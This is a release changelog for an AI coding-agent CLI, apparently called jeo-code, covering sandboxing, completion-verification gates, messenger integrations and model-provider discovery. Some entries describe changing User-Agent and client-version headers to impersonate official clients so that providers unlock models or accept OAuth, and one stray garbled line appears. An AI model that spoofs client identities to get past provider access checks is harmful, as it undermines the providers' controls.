
### Fixed
- **Completion gate no longer blocks read-only turns** - a `bash` or `computer` call now counts as a workspace mutation only when a host-side snapshot of the session workspace taken right before and after the call differs (`.git`, `.jeo` and `node_modules` excluded; content changes to an already-modified file are detected). Read-only commands such as `date`, `ls -a`, `osascript` or opening a browser tab complete without a test run. A failed or over-cap snapshot still counts as a mutation, and `write`, `edit`, mutating `debug` actions and `job`/`monitor` starts are unchanged.
- **Wrapped verification commands are recognized** - `cd <dir> && <verifier>`, `VAR=value` and `env -u NAME` prefixes, `timeout N`, `2>&1`, `uv run` / `poetry run` / `pipenv run`, absolute or relative paths to a verifier binary, and the `rtk` / `rtk test` wrappers now count as verification. Pipes, `;`, `||`, other redirections, command substitution and the existing mutating or non-executing flag exclusions are still rejected.
- **Unverified state no longer leaks across turns** - an earlier turn's unverified mutation blocks completion of later turns only while a `/goal` is active; ordinary turns and messenger thread follow-ups are judged on their own evidence.
- **Exhausted completions keep the answer** - when the gate rejects `done` after the maximum corrections, the result stays incomplete but shows the model's last answer under an `UNVERIFIED` marker with the gate reason, instead of replacing it. Messenger workers send that marked answer with a failure reaction (new `JEO_MESSENGER_UNVERIFIED` worker line) instead of the generic "The request could not be completed", and keep serving follow-ups. Route fallback, failover hints and the task tool's rate-limit reroute ignore rejected completions.

## [0.12.20] - 2026-11-04

The GitHub-only 0.12.19 release was not published to npm (its publish run failed a welcome-banner test); its changes, listed under [0.12.19], are included in this release.

### Fixed
- **Welcome banner test** — the resize test measured padded rows in UTF-16 units, so a wide (CJK or emoji) character in the latest changelog item made the publish gate fail even though the banner rendered correctly; it now uses the renderer's display-width measure.

## [0.12.19] - 2026-11-04

### Added
- **Managed messenger runtime** — a Discord messenger profile no longer runs whatever `jeo` entry happened to execute setup. When `jeo` is a package install, `jeo messenger setup` pins a private copy of the published package under `<profile>/runtime/<version>` (jeopi's `runtime-<version>` layout) and points the launcher at it; `jeo update` provisions the new version there, rewrites the launcher, restarts the installed service and prunes runtimes older than the predecessor kept for rollback. `jeo messenger update [--config <file>]` performs the same refresh on demand, and `jeo update --json` reports `messengersRefreshed` when any profile is registered. Setup run from a source checkout or compiled binary keeps an external launcher that updates leave alone, and says so. Re-running setup without `--service` now restarts an already installed service so the new launcher takes effect.
- **Messenger operator diagnostics** — `jeo messenger run` now logs each failed request to stderr with its stage (`prepare`, `reply`, `deliver`), an 8-character conversation id and the cause, plus bounded worker diagnostics (non-protocol worker stderr lines and abnormal exits). Users still receive only the generic failure text; message content and platform tokens never reach the log. Previously a worker that could not start (for example after the jeo checkout embedded in `run-discord.sh` was moved) produced only a `Failed` status in Discord and nothing in the service log.

### Verified (live Discord, 2026-11-04)
- A request-channel mention of the jeo-code bot failed with `The request could not be completed` while the launchd service ran from a deleted checkout (`error: Module not found ".../src/cli.ts"` reproduced locally). Re-running `jeo messenger setup --config ~/.jeo/discord/messenger.json --service --no-dm` from the live checkout regenerated the launcher, restarted `dev.jeo.messenger.discord`, and a follow-up mention returned the exact requested token in a new request thread with the hourglass-then-check reactions.

## [0.12.18] - 2026-11-04

### Changed
- **Session model follows the login** — a session opens on the configured default model, and only when the stored login can actually serve it (the provider has a live credential and, for built-in providers, the credential serves that specific model; ChatGPT OAuth serves only Codex ids). When it cannot, the session starts on the first authenticated model from recents, then role tiers, and prints a one-line notice naming the provider to log in to. The fallback is session-local; the saved default is never rewritten, and an explicit `--model`/`--model-role`/`--provider` pin still wins.
- **Resume opens on the default too** — `--resume`, `--resume-interactive` and `/session resume` no longer restore the model saved in the session header; a resumed session opens on the same default as a new one. `/model` and the picker still switch the model for the running session.

## [0.12.17] - 2026-11-04

### Fixed
- **Windows sandbox unmapped host paths** — a host path that matches no approved mount (`C:\…`, drive-relative `C:name`, UNC `\\server\share`, or a leading `\`) was forwarded to the Linux guest unchanged, where it is a *relative* name; a write to it succeeded and created an oddly named file inside the read-write workspace mount instead of being denied. It stayed inside the mount (no host path was written), but it violated the "unmounted paths are denied" contract. The supervisor now rejects such paths (tool arguments, `cwd`, and `exec` cwd) with `SANDBOX_POLICY: host path is outside approved mounts` before anything reaches the guest. POSIX hosts and mounted paths are unchanged. Found by `verify:sandbox` (`unmounted-sentinel`) on a native Windows host.
- **Windows shell resolution** — the `bash` tool, background jobs/monitors, and post-turn hooks spawned a bare `bash`, which on Windows resolves to WSL's `System32\bash.exe` (no `bun`, Windows paths absent). They now use the existing Git for Windows resolver, so verification commands no longer fail with exit 127 and hooks no longer time out.
- **Mid-turn premature stop** — plain-text progress narration after tools have run, or while mutations/hooks are pending, now bounces for a JSON tool call instead of ending the turn; a post-verification completion grace step and verification-cycle step-budget extensions keep iterative edit-test-fix loops from being cut off.
- **Live input** — mouse reports and terminal capability replies are stripped before they can reach the live draft; mid-turn file paths (`/tmp/a.ts`) and dollar amounts (`$100`) are steered to the model rather than treated as commands that abort the turn.
- **Subagents** — executors, read-only roles, and critics get bounded step-budget extensions, and a subagent whose `done` lacks the required role-contract sections is bounced once to complete them.

### Known issues
- **Windows `verify:discord`** — 27 of 101 focused Discord tests fail on a native Windows host, both with and without the changes in this release (measured on the pre-change commit; not measured on other platforms), so its authoritative report is `failed` there. At least the attachment-staging check rejects a private directory because Windows reports mode `0o666`; the remainder are not yet triaged.

## [0.12.16] - 2026-11-04

### Upgrade
- **Discord messenger:** Existing configurations whose `cwd` overlaps the messenger profile directory now fail closed. Set `cwd` to a directory disjoint from the profile before restarting; re-running setup preserves an explicitly configured `cwd` and does not relocate files. Changing `cwd` starts new sessions for existing threads.

### Fixed
- **Discord concurrency** — independent threads can progress concurrently, and same-thread follow-ups wait without occupying a worker slot; rejected full-queue requests receive a failure status without creating a thread.
- **Discord sandbox setup** — create fresh workspaces outside private configuration paths, validate workspace admission before replacing settings, include `sandbox_request` in the default tool list, and keep messenger profile files outside workspace and permission grants.
- **Antigravity model responses** — retry malformed function-call responses within the existing retry limit without executing incomplete tool calls or replaying already-streamed output.
- **Windows sandbox** — preserve owner-only ACL protection and serialize authority directory lifecycle.

## [0.12.15] - 2026-11-03

The GitHub-only 0.12.14 release was not published to npm; its changes (listed under [0.12.14]) are included in this release.

### Changed
- **Discord session continuity** — one persistent session per thread regardless of sender/message, FIFO within a thread and concurrency across sessions, without creating per-session worktrees. Existing terminal Discord control also requires isolation and preserves the local input draft.
- **Explicit local Docker isolation** — require `sandbox: {image, limits: {memoryBytes, pids, cpus}}`, an already-local Linux Bun image resolved to its immutable ID, network `none`, and workspace/approved mounts. No pull, dependency installation, remote Docker endpoint, or host fallback; macOS/Windows still execute a Linux guest shell. Parent-human `/sandbox status|approve <requestId>|deny <requestId>|revoke` controls require the authenticated actor's own session/current request revision; `sandbox_request {host, mode}` only requests access and cannot self-approve.
- **Private state and migration** — reject `independentSessions` except for its explicit removal by `jeo messenger setup`; reject legacy workspace transcript and raw-history storage with move guidance, never automatic copy/deletion. Full histories remain parent-only; derived learning remains shared. Reuse existing ECC skills/workflow installation without a global reinstall; snapshot protected global skills and read workspace/granted documents through the guest.

### Verified (local pre-release evidence)
- Full repository regression: `bun test` with `JEO_TEST_TERMINAL_FIFO=1` and inherited provider credentials/base-URL overrides cleared for the test process passed 4,437 tests, with 4 existing conditional skips and 0 failures (4,441 total across 386 files).
- `bun run build` and `bun run typecheck` passed. `bun run verify:sandbox` passed **20 macOS arm64 host / Linux x64 guest contracts**, confirmed container removal, and removed its fixtures. The verifier requires an already-local image and Docker; it does not install prerequisites.
- Copied `dist/jeo` standalone qualification: `bun test test/sandbox-terminal-fifo.test.ts test/sandbox-requester-reachability.test.ts test/sandbox-metadata-privacy.test.ts test/sandbox-worker-ipc-shutdown.test.ts` with `JEO_TEST_TERMINAL_FIFO=1` and `JEO_TEST_CLI_BINARY` set to the absolute `dist/jeo` path passed 16 tests, 0 failed, 151 assertions. It verified rejected private-IPC bad frames; active guest shutdown with no signals, a matching stderr ACK, exit 143 and container removal; natural EOF exit 0; and immediate startup shutdown before any model call.
- Protected-worker shutdown sends a private Bun IPC exact-nonce frame instead of SIGTERM. Parent cleanup ACK plus actual worker exit remains the gate; a missing or throwing `send` quarantines the worker with no signal fallback (no SIGTERM/SIGKILL), and signal-only termination is not relied on for Windows. Focused pool tests passed 75, 0 failed.
- Current source wrappers preserve the teardown cleanup owner, bounded shutdown waits, human per-session grants, one persistent thread/FIFO, and the shared workspace. Legacy workspace history in `.jeo/memory/raw`, `.jeo/sessions`, or `.jeo/messenger-sessions` fails closed until deliberately relocated; no automatic copy or deletion occurs.

### Verified (Linux x64 GitHub Actions dry-run, completed)
- Ubuntu 24.04 Linux x64 [run 41696052194](https://github.com/akillness/jeo-code/actions/runs/41696052194) at source `d44ef5a1b1ec5b44e4607dfc20976f73b3b92265` is now COMPLETED SUCCESS. It is a dry-run, recorded separately from the local macOS arm64 checks above.
- Primary `bun test`: 4422 pass, 19 skip, 0 fail, 4441 total across 386 files. The separate mandatory browser step passed 15, 0 failed; those 15 browser cases were skipped in the primary process, leaving 4 existing conditional skips.
- The real native Ubuntu 24.04 / Linux x64 sandbox verifier passed 20 contracts. Collision evidence: `hostSentinelsUnchanged=true`, `unwritableNamespaceWriteDenied=true`, `tmpNamespaceCollision=true`, `collisionWriteWasGuestPrivate=true`.
- `pack:check` passed 329 files; the packed CLI runner and launch booted; the npm dry-run passed. No real npm publish occurred, and the binary job was intentionally skipped in the dry-run.
- The Linux `/tmp` namespace-collision contract proves together that host sentinels are preserved, the session-private `/tmp` shadows the colliding path inside the guest, and a write to the unwritable namespace is denied. This tightens the isolation test; it does not imply a production escape, and no assertion was weakened.

### Limitations
- The local macOS checks above do not qualify native Linux or Windows hosts. The Linux x64 GitHub Actions dry-run above completed successfully but is not an all-OS qualification and is not a published npm release. Native Windows is not qualified, and live Discord is not qualified. A Linux guest on macOS does not qualify native hosts.
- Worker/container cleanup must be confirmed; errors or unconfirmed removal must not be reported as success.
- Tagged release CI results are recorded separately from this local pre-release evidence.

### Fixed
- **Release verification** — make subprocess tests reliable on Linux and gate release binaries on successful npm publishing.
- **Background process lifecycle** — `job`/`monitor` shells now run under a group-pinning lease holder: descendants that keep stdout/stderr open after the shell exits are killed through the still-pinned process group, a one-shot monitor stopped after its first line reports `killed`, and a lost lease or a pipe holder that left the group is reported as unresolved instead of success (no signal is ever sent to a released or reaped process group).

## [0.12.14] - 2026-11-03

### Fixed
- **Discord on Windows** — improve setup cancellation, launcher handling, and progress privacy; explain notification daemon state.
- **Discord model selection** — choose from the authenticated provider's live models, preserve session continuity across model changes, and reject unverifiable choices.
- **Completion evidence** — expose background process failures and require fresh verification after unobserved jobs and monitors settle.
- **Provider responses** — reject truncated or explicitly incomplete model responses instead of reporting completion.

## [0.12.13] - 2026-11-03

### Fixed
- **Discord messenger progress** — update the status message with only the latest activity on one line instead of accumulating previous steps.

## [0.12.12] - 2026-11-03

### Fixed
- **Discord messenger progress** — show safe, throttled step and tool updates in a single request status message, retaining recent activity and marking completion, failure, or cancellation without exposing tool arguments or output.

## [0.12.10] - 2026-11-02
## [0.12.11] - 2026-11-02

### Added
- **Subagent lifecycle & verbosity control (jeopi parity)** — subagent control tool now supports safe pause directives (`pause`), resuming (`resume`), output verbosity scoping (`receipt` | `preview` | `full`), result limits (`limit: 1..50`), and strict ID security validation.
- **jeo-skills workflow integration** — auto-discovery across `.agent-skills` paths, dynamic task-relevant workflow guidance ranking in prompt sections, and seamless integration with independent deterministic router harness engines.
- **Messenger live activity streaming & isolated sessions** — Discord/messenger sessions stream fine-grained step & tool activity in real-time, preserve finished audit messages, support per-call isolated sessions (`independentSessions`), and enable sandbox & computer use by default.


### Added
- **Messenger computer use** — explicitly allow authorized messenger sessions to use the host computer tool, independently of the global computer setting. Host desktop and filesystem access are shared and not sandboxed.

### Fixed
- **Literal worker tool isolation** — prevent environment-provided tool lists from bypassing a messenger worker's explicit allowlist.

## [0.12.9] - 2026-11-02
≔14c4+
- **Discord model policy** — optionally pin a Discord worker model and fall back on persistent usage or quota exhaustion before any tool execution; other platforms and global routing retain their own settings.

### Added
- **Discord session files and control** — local opt-in enables authorized Discord prompts to use host session tools and exchange staged attachments; see the [Discord guide](docs/integrations/discord.md) for limits, public visibility, and revocation boundaries.
- **Discord messenger gateway** — guided `jeo messenger setup`, local configuration checking, and a separate gateway with per-conversation persisted sessions, opt-in host tools, threaded replies, and optional bounded attachments. See the [messenger guide](docs/integrations/messenger.md).

## [0.12.7] - 2026-10-18
_Repair desktop screenshot vision feedback, macOS scrolling, complete drag gestures, and keyboard normalization._

### Fixed
- **Screenshot vision feedback** — carry PNG attachments through tool execution, batches, and native Anthropic/OpenAI Responses replay instead of spilling base64 as text. Preserve CLI screenshot base64 stdout.
- **Desktop input** — use Quartz scroll events on macOS (cliclick `w:` waits rather than scrolling), release the mouse after dragging on macOS/Linux, normalize macOS key aliases/modifier combinations, and terminate Linux text options before user text.
- **Execution reliability** — drain subprocess pipes concurrently with exit, use collision-resistant screenshot paths, reject non-finite numeric inputs and out-of-range waits/scrolls, and explicitly reject unsupported platforms. Existing enablement/supervisor gates remain unchanged.

### Documentation
- Added [desktop setup and troubleshooting](docs/computer-use.md), including platform requirements, OS permissions, coordinate caveats, and supported action semantics.

## [0.12.6] - 2026-10-17
_Preserve OpenAI subscription authentication behind configured proxies, isolate account catalogs, and give provider-specific recovery instructions while retaining Antigravity OAuth calls._

### Fixed
- **OpenAI subscription startup behind a configured proxy** — account-confirmed Codex models keep their OAuth transport instead of sending a keyless request to the OpenAI-compatible endpoint. Cold calls confirm the subscription catalog first; explicit per-call URLs, configured proxy keys, and endpoint-discovered models retain their existing routes. Subscription requests use the direct Codex backend, not the configured proxy.
- **Provider-specific authentication recovery** — HTTP 401/403 errors name the appropriate login or API-key configuration, omit unrelated Antigravity advice for OpenAI, preserve exact status codes, and no longer treat a structured non-authentication failure as a credential rejection merely because its body mentions 401.
- **Account-bound subscription catalogs** — distinguish opaque bearer identities without exposing tokens, reject discovery results that finish after an account switch, share concurrent same-account catalog requests, and keep cancellation of one caller from interrupting other callers.

## [0.12.5] - 2026-10-17
_Antigravity and Kimi provider support in interactive setup, Kimi live model cache rehydration, immediate discovery caching on provider probing._

### Added
- **Interactive Setup Provider Options** (`src/commands/setup.ts`, `src/commands/setup-helpers.ts`) — added `antigravity` (Google Cloud Code Assist OAuth) and `kimi` (Moonshot API key / Kimi Code OAuth) to interactive setup provider selection, enabling browser OAuth, bearer token paste, or API key configuration with default models (`antigravity/gemini-3-flash`, `kimi-k2.5`). Updated `buildEnabledProviders` to recognize configured `kimi` credentials.
- **Kimi Live Model Cache Rehydration** (`src/ai/model-cache.ts`) — cache hits for Kimi OAuth (`provider === 'kimi' && source === 'oauth'`) now rehydrate `recordLiveKimiCodeModels(entry.models)` alongside OpenAI Codex models.
- **Immediate Model Cache on Provider Probe** (`src/commands/provider.ts`) — successful `jeo provider test <id>` and `jeo provider add` probing now immediately writes discovered custom/compatible models to the disk cache (`writeModelCache([result])`).

### Fixed
- **Model Cache Key Scoping** (`src/ai/model-cache.ts`) — fixed `keyOf` helper scoping and included `kimi` in source distinction so OAuth and API key catalogs do not clobber each other.
- **OAuth Token Preservation in Setup** (`src/commands/setup.ts`) — fixed `delete next.oauth` condition to check `Object.keys(next.oauth).length === 0` so non-Anthropic/OpenAI/Gemini OAuth credentials (such as `antigravity` or `kimi`) are not inadvertently dropped on save.
- **Auth Import Model Reporting** (`src/commands/auth.ts`) — added `antigravity` reporting to `reportLiveModels` following Gemini OAuth import.

## [0.12.4] - 2026-10-17
_Refresh Antigravity provider (`antigravity/*`) account catalogs with `antigravity/hub/2.23.1` so entitled Gemini 4 Argon and Gemini 3.8 Flash tiers appear directly in `/model provider antigravity`._

### Fixed
- **Antigravity provider client identity & Argon catalog visibility** (`src/ai/providers/antigravity.ts`, `src/ai/model-discovery.ts`) — updated `getAntigravityUserAgent()` from `antigravity/1.104.0` to `antigravity/hub/2.23.1` (`jeopi` v16.6.3 parity) so `daily-cloudcode-pa.googleapis.com/v1internal:fetchAvailableModels` returns entitled `gemini-4-argon-{low,medium,high}` and `gemini-3.8-flash-*` tiers. Preserved named non-recommended chat models (`displayName`) alongside `agentModelSorts`/`tieredModelIds`/`defaultAgentModelId` while excluding explicit non-chat (`tabModelIds`, `imageGenerationModelIds`, `audioTranscriptionModelIds`, `deprecatedModelIds`), internal, and unnamed rows.
- **Client-UA-scoped Antigravity model cache invalidation** (`src/ai/model-cache.ts`) — included `getAntigravityUserAgent()` in `antigravityAccountScope` so client User-Agent updates immediately invalidate stale cached model lists without waiting for the 6-hour TTL.
- **In-name `-medium` thinking depth recognition** (`src/ai/providers/gemini.ts`, `src/ai/model-catalog.ts`) — `geminiNamedEffort` and `inferCatalogMetadata` now recognize `-medium` model suffixes (`gemini-4-argon-medium`, `gemini-3.8-flash-medium`) so unset `reasoningEffort` defaults to `medium` thinking depth.

### Verified
- Focused Antigravity/Gemini/discovery/catalog regression suites (`175 pass, 0 fail`), `bun run typecheck`, `bun run build`, `bun run pack:check`, and live `antigravity/gemini-4-argon-{low,medium,high}` discovery + `antigravity/gemini-4-argon-medium` inference (`HTTP 200`).

## [0.12.3] - 2026-10-17
_Anthropic static model catalog trimmed to claude-5.x with live API discovery, and `/route off` strictly fixes the active model with no failover._

### Changed
- **Anthropic claude-4.x entries removed from the static catalog** (`src/ai/model-catalog.ts`) — `claude-opus-4-8`, `claude-opus-4-7`, `claude-sonnet-4-6`, `claude-opus-4-6` dropped. Static catalog is now a fallback-only claude-5.x set (`sonnet-5-5`, `opus-5-5`, `sonnet-5`, `fable-5`, `mythos-5`).
- **`sonnet` / `opus` built-in aliases updated to claude-5.5** (`src/ai/model-registry.ts`) — `sonnet` → `claude-sonnet-5-5`, `opus` → `claude-opus-5-5`.
- **Live `https://api.anthropic.com/v1/models` is the primary model source** — when logged in, the API returns the account's actual available models; the static catalog serves as fallback only.
- **`/route off` fixes the model with no failover** (`src/commands/launch.ts`, `src/commands/launch/route-slash.ts`, `src/agent/task-tool.ts`) — when routing is off (via config or `/route off`), neither main turns nor delegated subagents bail early or fail over to equivalent models on 429/refusal, and `/route` status reports `routing: off (this session) — model fixed, no failover`.

### Fixed
- **Provider-qualified catalog entries no longer hijack bare model IDs** (`src/ai/model-catalog.ts`, `src/ai/model-catalog-compat.ts`) — `findCatalogModel`, `findCatalogEntry`, and `catalogMetadata` only match a bare `providerModel` when the catalog row itself is not provider-qualified (`!canonical.startsWith(`${provider}/`)`), preventing `antigravity/claude-sonnet-4-6` from misrouting bare `claude-sonnet-4-6` to `antigravity`.

### Verified
- `bun run typecheck`, `bun run pack:check`, and full regression suites green.

## [0.12.2] - 2026-10-16
_Select Argon through the official agy full agent, with its own live catalog and session, separately from jeo's Cloud Code Assist backend._

### Added
- **Explicit official CLI bridge** — `agy/<official-cli-slug>` runs the installed, externally authenticated official agent. `/model provider agy` reads its live `agy models` list without inventing static availability or assuming the CLI and jeo OAuth use the same account. CLI catalogs remain process-local.
- **CLI-owned execution and session resume** — each jeo session preserves its own upstream conversation ID and exact model. The CLI owns its tools, sandbox and permissions; jeo approvals do not mediate inner tool calls. This text-only profile is opt-in, excluded from automatic raw-model/subagent routing, and rejects jeo-only tool/system/step/thinking controls it cannot enforce.

### Fixed
- **CCA tier/default model discovery** — combine `agentModelSorts`, `tieredModelIds` and `defaultAgentModelId`; preserve exact backend IDs and account scoping. Malformed normalized IDs cannot replace a known-good account catalog; authoritative empty lists remain empty. This does not claim direct CCA Argon access.
- **CLI failure boundaries** — validate relevant stream events and resumed conversation identity, preserve quota/auth/permission errors without fallback, sanitize terminal diagnostics, and bound cancellation, timeout and child-process cleanup.

### Verified
- Isolated source and compiled **0.12.2** turns with `--model agy/gemini-4-argon-low --plan --no-tui --no-session --no-skills` completed with exit **0**. The compiled run reported **30.6k input / 13 output tokens**. Availability still depends on the official CLI's signed-in account and quota.
- Focused CLI/account regressions: **203 pass, 0 fail** across 9 files. Typecheck, standalone build and the **299-file** npm package/import-closure gate passed.

## [0.12.1] - 2026-10-16
_Logged-in OpenAI subscription models were invisible on proxy-configured machines._

### Fixed
- **OpenAI OAuth catalog discarded when a custom base URL is set** (`src/ai/model-discovery.ts`) — with `OPENAI_BASE_URL`/config `openaiBaseUrl` configured, discovery dropped the stored OAuth credential, probed the proxy keyless (`auth rejected`), and the Codex second pass never fired (it only covered `api_key` primaries). OpenAI has no static fallback by design, so the picker showed zero models despite a valid login. New `codexCatalog` option queries the ChatGPT subscription catalog ignoring any custom base URL; `discoverModels` now appends it whenever the primary pass did not already return the OAuth catalog. The post-login report (`jeo auth login openai`) uses it too.

### Verified
- Live on a proxy-configured machine: `openai` rows went from 1 failed keyless row to keyless-fail + 7-model OAuth catalog; `providerPickEntries` returns 7 rows. `bun run typecheck` clean; discovery suites green including 2 new regression tests.

## [0.12.0] - 2026-10-16
_Karpathy behavioral guardrails become always-on discipline, and skill routing gains an ECC single-harness inventory plus a Jev-style advisory router._

### Added
- **Bundled `karpathy-guidelines` skill** (`src/prompts/skills/karpathy-guidelines/SKILL.md`, registered in `src/skills/catalog.ts`) — the four `multica-ai/andrej-karpathy-skills` principles (think before coding, simplicity first, surgical changes, goal-driven execution), operationalized for jeo: ambiguity handling points at `deep-interview`, goal-driven verification points at the done-verification gate. Guidance-only, no executor or MCP tool.
- **Always-on `KARPATHY_DISCIPLINE` prompt block** (`src/agent/engine.ts`, `src/commands/launch.ts`) — appended to `executorSystemPrompt()` and the interactive system prompt alongside `WORKING_DISCIPLINE`. Existing discipline constants are byte-stable; the Karpathy block is additive. The JEO workflow-routing brief now states the guidelines apply to every coding turn without an explicit skill invocation.
- **ECC + Jev-style skill router** (`src/agent/skill-router.ts`, `docs/ecc-jev-routing.md`) — heuristic advisory `routeSkillsForTask()` (Jev `route-skills` parity: gate 0.30 / fit 0.30, `sharded` vs `shortlist` strategy, top-k 3, stopword-filtered overlap with a decisive explicit-name bonus, fail-open explicit-none) plus `inventorySkillConflicts()` (ECC single-harness rule: one skill identity, one source — duplicate normalized names from distinct paths are reported, never silently mixed). The router only suggests; `$skill` remains the sole execution entrypoint and the model is never switched.
- **ECC/Jev operation-flow doc** (`docs/ecc-jev-routing.md`) — source analysis of `andrej-karpathy-skills`, ECC, and the Jev control plane, with the jeo-code mapping table and the per-turn flow.

### Verified
- `bun run typecheck` clean; new `test/karpathy-skill-router.test.ts` (8 tests: skill registration, four-principle prompt wiring, explicit-name routing, gate/fit explicit-none, sharded/shortlist strategy, inventory conflicts) green alongside the skill/prompt/engine suites (228 pass across 17 files).

## [0.11.6] - 2026-10-16
_Live Antigravity account model discovery now serves the actual account's available models instead of assuming static availability._

### Added
- **Live Antigravity model discovery scoped to account** (`src/ai/model-discovery.ts`, `src/commands/launch.ts`) — OAuth account's real `agentModelSorts` models from the Cloud Code Assist endpoint are cached and rehydrated at launch, scoped to the selected account. Picker `/model provider antigravity` and `/agents <role> provider antigravity` offer only the account's live model list (no static fallback catalog, no Argon guarantee for every account). Empty or failed discovery is reported honestly.

### Changed
- **Model picker account scoping** — OpenAI and Antigravity pickers honor the selected OAuth account; prior-account stale models are suppressed. Cache keys include provider, account ID, and source (oauth/api_key) for isolation.

### Fixed
- **Picker empty results** — an authoritative empty Antigravity account list no longer falls back to fabricated static rows. Project lookup is best-effort; mismatches between discovered and stored project IDs are handled safely.

### Verified
- Live Antigravity OAuth account discovery: account scope is honored on picker refresh and cache refresh. Model picker respects discovered list with no static fallback. `bun run typecheck` clean.

## [0.11.5] - 2026-10-04
_Anthropic login now runs Opus 5.5 and Sonnet 5.5 as the selected models: the OAuth client version gate and incompatible fast-mode temperature are fixed, with real request and streaming responses verified._

### Added
- **Anthropic 5.5 model selection** — `opus5.5` / `opus-5.5` select `claude-opus-5-5`; `sonnet5.5` / `sonnet-5.5` select `claude-sonnet-5-5`. Catalog metadata reflects the official 1M context, 128K output and adaptive-thinking support; Opus 5.5 pricing is $4 input / $20 output per million tokens.

### Fixed
- **Opus 5.5 rejected after OAuth login** — update the shared request User-Agent and billing-header client version from 2.1.63 to 2.1.289, satisfying Anthropic's observed 2.1.280 minimum. The companion Anthropic web-search OAuth path uses the same supported version.
- **Fast-mode 5.5 requests rejected on temperature** — omit custom temperature for Opus/Sonnet 5.5 and newer before the first request; retain the selected wire model and existing older-model recovery behavior.

### Changed
- **Anthropic setup recommendation and automatic routing** — Sonnet 5.5 is the recommended setup model and high-tier automatic pick; the complex-tier automatic pick moves from Fable 5 to Opus 5.5 under the existing catalog ranking. Explicit model pins and the legacy bare `opus` / `sonnet` aliases remain unchanged.

### Verified
- Real Anthropic OAuth requests returned HTTP 200 with exact `claude-opus-5-5` and `claude-sonnet-5-5` response identities in both low-effort and fast mode. Both models also completed real streaming requests with matching `message_start.model` and `message_stop`.
- Modified behavioral regressions: 292 pass, 0 fail across 11 files; `bun run typecheck` passed. Regression coverage enforces OAuth client version eligibility, first-request sampling compatibility, exact model preservation, setup defaults, pricing and web-search headers.

## [0.11.4] - 2026-10-01
_The release pipeline could not actually release: 13 tests failed on Linux CI only, and the stored npm token no longer authenticated. Both are fixed at the root — the suite is order-independent, and publishing no longer depends on a secret that can expire._

### Fixed
- **CI test gate was order-dependent** (`test/stdio-override.ts`, `test/launch-flags.test.ts`, `test/review-fixes.test.ts`, `test/terminal-restore.test.ts`, `test/tui-app.test.ts`, `test/tui-renderer.test.ts`) — three files redefined `process.stdout.isTTY`/`columns`/`rows` with a bare `Object.defineProperty` (non-writable) and restored only when an own descriptor had existed, so on a non-TTY stdout the property stayed read-only; the next file to assign it threw "Attempted to assign to readonly property", and `terminal-restore`'s stranded fake stdin then broke every later launch test (12 failures, Linux CI only, since Bun runs files in readdir order). Overrides now restore the exact prior descriptor or delete the property.
- **`npm-publish.yml`** — the browser tool tests run in their own `bun test` process (`JEO_SKIP_BROWSER_TESTS=1` for the main suite, `JEO_REQUIRE_BROWSER=1` for `test/browser-tool.test.ts`): in-process Chromium launch/teardown intermittently made the first later CLI spawn exit 0 with empty stdout on GitHub runners. `test/launch-oneshot-slash.test.ts` now asserts the child's exit code and includes its stderr in the failure. Actions bumped to `checkout@v7`/`setup-node@v7`/`upload-artifact@v7`, runner pinned to `ubuntu-24.04`.

### Changed
- **npm publishing moved to trusted publishing (OIDC)** (`.github/workflows/npm-publish.yml`) — the workflow no longer reads an `NPM_TOKEN` secret (the stored one no longer authenticates: CI's `npm whoami` failed, so the token path could not publish anyway). It upgrades npm to ≥ 11.5.1, checks the OIDC prerequisites (`id-token: write`), and publishes with provenance. npm's registered trusted publisher for `jeo-code` is GitHub Actions / `akillness/jeo-code` / `npm-publish.yml` (`npm trust list jeo-code`). npm is restricting bypass-2FA tokens from Aug 2026 and ending direct publishing with them in Jan 2027, so the token path had a shelf life regardless.
- **`pack:check` reads npm 12's `pack --json` output** (`scripts/check-package.ts`) — npm ≥ 12 prints `{ "<name>": manifest }` where npm ≤ 11 printed `[manifest]`, so the gate reported every required file as missing once CI upgraded npm. Both shapes are accepted and pinned by a test.
- **A dry run on an already-released ref** reports "already published" instead of failing on npm's cannot-publish-over check.

### Verified
- Full publish workflow dry run on GitHub runners: browser hard gate, typecheck, main suite (3622 pass), browser-tool suite (15 pass), `pack:check`, packed-tarball boot smoke, OIDC prerequisites — all green, zero error/warning annotations.

## [0.11.3] - 2026-10-01
_Remote control grew from one Telegram bot into one shared daemon serving Telegram, Discord, and Slack — and the workflow gates that were meant to block unverified work (`approve`/`team` plan identity, `done` re-checks, the autopilot ratchet) now actually block it._

### Added
- **Discord notification & remote control parity** — `jeo notify setup --provider discord` configures a Discord channel and allowed user IDs; same daemon serves both Telegram and Discord, pushing subagent state edges only. Inbound `/subagents`, `/steer`, `/cancel` commands work identically on Discord (allowed-user-ID-scoped). Requires bot `Message Content` intent and channel permissions (`View Channel`, `Send Messages`).
- **Telegram challenge-pairing and group allowlist** — `jeo notify setup --provider telegram` without explicit `--chat-id` displays a time-limited challenge code; send it to the bot within 120 seconds to pair. Groups require explicit `--allowed-user-ids` (comma-separated Telegram user IDs). Use `jeo notify test --provider telegram` for explicit outbound verification.
- **Daemon readiness distinction** — `jeo daemon status` and `jeo notify status` distinguish process initialization from platform connectivity. `initialized` does not prove a successful Telegram poll, Discord Gateway handshake, or Slack Socket Mode connection. `jeo notify health` checks bot identity and destination access; `jeo notify test` sends an actual message.
- **Plain-text credential storage** — Telegram, Discord, and Slack credentials are stored in `~/.jeo/config.json` under their `notifications` entries. Authentication uses the corresponding official provider APIs; tokens are not included in chat output or logs. Telegram uses direct Bot API polling, Discord uses REST + Gateway WebSocket, and Slack uses Web API + Socket Mode. Aside is a research reference, not a runtime dependency.
- **Bounded retries and orphan recovery** — provider-specific retry and backoff policies bound recovery; Slack does not blindly retry an uncertain POST. Telegram polling has separate error backoff. A stale daemon lock from a dead process can be reclaimed on `jeo daemon start`.
- **Direct remote controls with session ACK** — `/steer` and `/cancel` use typed controls authorized by the configured human allowlist and chat/channel/workspace boundary. Replies reflect the local session's correlated ACK; timeout, rejection, and shutdown do not count as successful execution. Allowlisted operators must be trusted with local agent capabilities.
- **Slack Socket Mode integration** — `jeo notify setup --provider slack --token-env JEO_SLACK_BOT_TOKEN --app-token-env SLACK_APP_TOKEN --channel-id <ID> --allowed-user-ids <HUMAN_ID>` validates bot identity (`auth.test` + `bots.info`), destination access (`conversations.info`, bot must be a member, workspace pinned to the token's team), and Socket Mode URL acquisition without opening a socket. The shared daemon posts notifications to the channel and routes replies in a session notification's thread back to that session (24 h); literal `/sessions`, `/subagents`, `/send`, `/steer`, `/cancel` work as `@bot` text or as registered Slack slash commands. Offline tests and scoped code, security, and TypeScript reviews passed. Live Slack connectivity remains unverified because bot/app credentials are not configured.
